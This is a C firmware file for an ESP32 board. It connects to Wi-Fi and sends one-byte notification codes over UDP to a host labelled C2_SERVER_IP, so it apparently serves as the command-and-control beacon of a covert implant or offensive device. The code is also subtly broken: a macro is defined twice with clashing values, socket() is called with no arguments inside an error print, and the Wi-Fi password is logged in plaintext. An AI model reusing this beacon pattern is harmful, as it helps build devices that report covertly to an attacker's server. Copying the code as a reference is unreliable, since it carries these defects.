#include <string.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/event_groups.h"
#include "esp_mac.h"
#include "esp_wifi.h"
#include "esp_event.h"
#include "esp_log.h"
#include "esp_netif_net_stack.h"
#include "esp_netif.h"
#include "nvs_flash.h"
#include "lwip/inet.h"
#include "lwip/netdb.h"
#include "lwip/sockets.h"
#if IP_NAPT
#    include "lwip/lwip_napt.h"
#endif
#include "lwip/err.h"
#include "lwip/sys.h"

#include "net.h"

/* STA Configuration */

#if CONFIG_ESP_WIFI_AUTH_OPEN
#    define ESP_WIFI_SCAN_AUTH_MODE_THRESHOLD WIFI_AUTH_OPEN
#    define ESP_WIFI_SCAN_AUTH_MODE_THRESHOLD WIFI_AUTH_WPA_WPA2_PSK
#elif CONFIG_ESP_WIFI_AUTH_WPA3_PSK
#    define ESP_WIFI_SCAN_AUTH_MODE_THRESHOLD WIFI_AUTH_WPA3_PSK
#elif CONFIG_ESP_WIFI_AUTH_WPA2_WPA3_PSK
#    define ESP_WIFI_SCAN_AUTH_MODE_THRESHOLD WIFI_AUTH_WPA2_WPA3_PSK
#elif CONFIG_ESP_WIFI_AUTH_WAPI_PSK
#    define ESP_WIFI_SCAN_AUTH_MODE_THRESHOLD WIFI_AUTH_WAPI_PSK
#elif CONFIG_ESP_WIFI_AUTH_WPA2_PSK
#    define ESP_WIFI_SCAN_AUTH_MODE_THRESHOLD WIFI_AUTH_WPA2_PSK
#endif

#define SSID            "REDACTED"
#define PASSWORD        "REDACTED"
#define C2_SERVER_IP    "192.168.0.143"
#define C2_SERVER_PORT  12345
#define MAX_STA_RETRY   5
#define WIFI_GOT_IP_BIT BIT0

const char * TAG_STA = "wifi-station";

static EventGroupHandle_t s_wifi_event_group = 0;

static void wifi_event_handler(void *           arg,
                               esp_event_base_t event_base,
                               int32_t          event_id,
                               void *           event_data)
{
    if (event_base == IP_EVENT && event_id == IP_EVENT_STA_GOT_IP)
    {
        ip_event_got_ip_t * event = (ip_event_got_ip_t *)event_data;

        /* Get IP info */
        ESP_LOGI("wifi-station", "IP: " IPSTR, IP2STR(&event->ip_info.ip));

        /* Notify that we got an IP */
        xEventGroupSetBits(s_wifi_event_group, WIFI_GOT_IP_BIT);
    }
    else if (event_base == WIFI_EVENT && event_id == WIFI_EVENT_STA_START)
    {
        esp_wifi_connect();
        ESP_LOGI(TAG_STA, "Station started");
    }
}

/**
 * @brief Initialize Wi-Fi in station mode.
 * @return Pointer to the initialized station interface.
 */
static esp_netif_t * wifi_init_sta(void)
{
    esp_netif_t * esp_netif_sta = esp_netif_create_default_wifi_sta();

    wifi_config_t wifi_sta_config = {
        .sta = {
            .ssid = SSID,
            .password = PASSWORD,
            .scan_method = WIFI_ALL_CHANNEL_SCAN,
            .failure_retry_cnt = MAX_STA_RETRY,
            /* Authmode threshold resets to WPA2 as default if auth mode threshold equals WIFI_AUTH_OPEN
             * and password matches WPA2 standards (password len => 8).
             * If you want to connect the device to deprecated WEP/WPA networks, Please set the threshold value
             * to WIFI_AUTH_WEP/WIFI_AUTH_WPA_PSK and set the password with length and format matching to
             * WIFI_AUTH_WEP/WIFI_AUTH_WPA_PSK standards.
             */
            .threshold.authmode = ESP_WIFI_SCAN_AUTH_MODE_THRESHOLD,
            .sae_pwe_h2e = WPA3_SAE_PWE_BOTH,
        },
    };

    ESP_ERROR_CHECK(esp_wifi_set_config(WIFI_IF_STA, &wifi_sta_config));
    ESP_LOGI(TAG_STA, "wifi_init_sta finished.");

    return esp_netif_sta;
}

int net_init(void)
{
    int status_code = FAILURE;

    ESP_ERROR_CHECK(esp_netif_init());
    ESP_ERROR_CHECK(esp_event_loop_create_default());

    // Initialize NVS
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES ||
        ret == ESP_ERR_NVS_NEW_VERSION_FOUND)
    {
        ESP_ERROR_CHECK(nvs_flash_erase());
        ret = nvs_flash_init();
    }
    ESP_ERROR_CHECK(ret);

    /* Register event handlers */
    s_wifi_event_group = xEventGroupCreate();

    ESP_ERROR_CHECK(esp_event_handler_instance_register(
        IP_EVENT, IP_EVENT_STA_GOT_IP, &wifi_event_handler, NULL, NULL));
    ESP_ERROR_CHECK(esp_event_handler_instance_register(
        WIFI_EVENT, WIFI_EVENT_STA_START, &wifi_event_handler, NULL, NULL));

    /*Initialize WiFi */
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    ESP_ERROR_CHECK(esp_wifi_init(&cfg));
    ESP_ERROR_CHECK(esp_wifi_set_mode(WIFI_MODE_STA));

    /* Initialize STA */
    ESP_LOGI(TAG_STA, "ESP_WIFI_MODE_STA");
    esp_netif_t * esp_netif_sta = wifi_init_sta();
    if (NULL == esp_netif_sta)
    {
        ERRORPRINTF("Failed to initialize STA");
        goto EXIT;
    }

    /* Start WiFi */
    ESP_ERROR_CHECK(esp_wifi_start());

    /* Wait for IP */
    EventBits_t bits = xEventGroupWaitBits(s_wifi_event_group,
                                           WIFI_GOT_IP_BIT,
                                           pdFALSE,
                                           pdFALSE,
                                           pdMS_TO_TICKS(10000));

    /* xEventGroupWaitBits() returns the bits before the call returned,
     * hence we can test which event actually happened. */
    if (bits & WIFI_GOT_IP_BIT)
    {
        ESP_LOGI(TAG_STA,
                 "Successfully connected to ap SSID: %s password: %s",
                 SSID,
                 PASSWORD);
    }
    else
    {
        ESP_LOGE(TAG_STA, "UNEXPECTED EVENT");
        goto EXIT;
    }

    /* Set sta as the default interface */
    esp_netif_set_default_netif(esp_netif_sta);

    status_code = SUCCESS;
EXIT:
    return status_code;
}

int send_notification(noti_t notification_type, size_t message_len)
{
    int     status_code       = FAILURE;
    int     sock              = ERROR;
    uint8_t notification_code = (uint8_t)notification_type;

    if (0 == message_len)
    {
        ERRORPRINTF("Invalid parameters");
        goto EXIT;
    }

    /* Create socket */
    sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0)
    {
        ERRORPRINTF(socket());
        goto EXIT;
    }

    /* Set up destination address */
    struct sockaddr_in dest_addr;
    memset(&dest_addr, 0, sizeof(dest_addr));
    dest_addr.sin_family      = AF_INET;
    dest_addr.sin_port        = htons(C2_SERVER_PORT);   // Destination port
    dest_addr.sin_addr.s_addr = inet_addr(C2_SERVER_IP); // Destination IP

    /* Send notification */
    DEBUGPRINTF("Sending \"%02x\" to %s:%d",
                notification_code,
                C2_SERVER_IP,
                C2_SERVER_PORT);
    if (sendto(sock,
               &notification_code,
               sizeof(notification_code),
               0,
               (struct sockaddr *)&dest_addr,
               sizeof(dest_addr)) < 0)
    {
        ERRORPRINTF("Failed to send notification");
        goto EXIT;
    }

    status_code = SUCCESS;
EXIT:
    if (sock >= 0)
    {
        close(sock);
    }
    return status_code;
}

// EOF
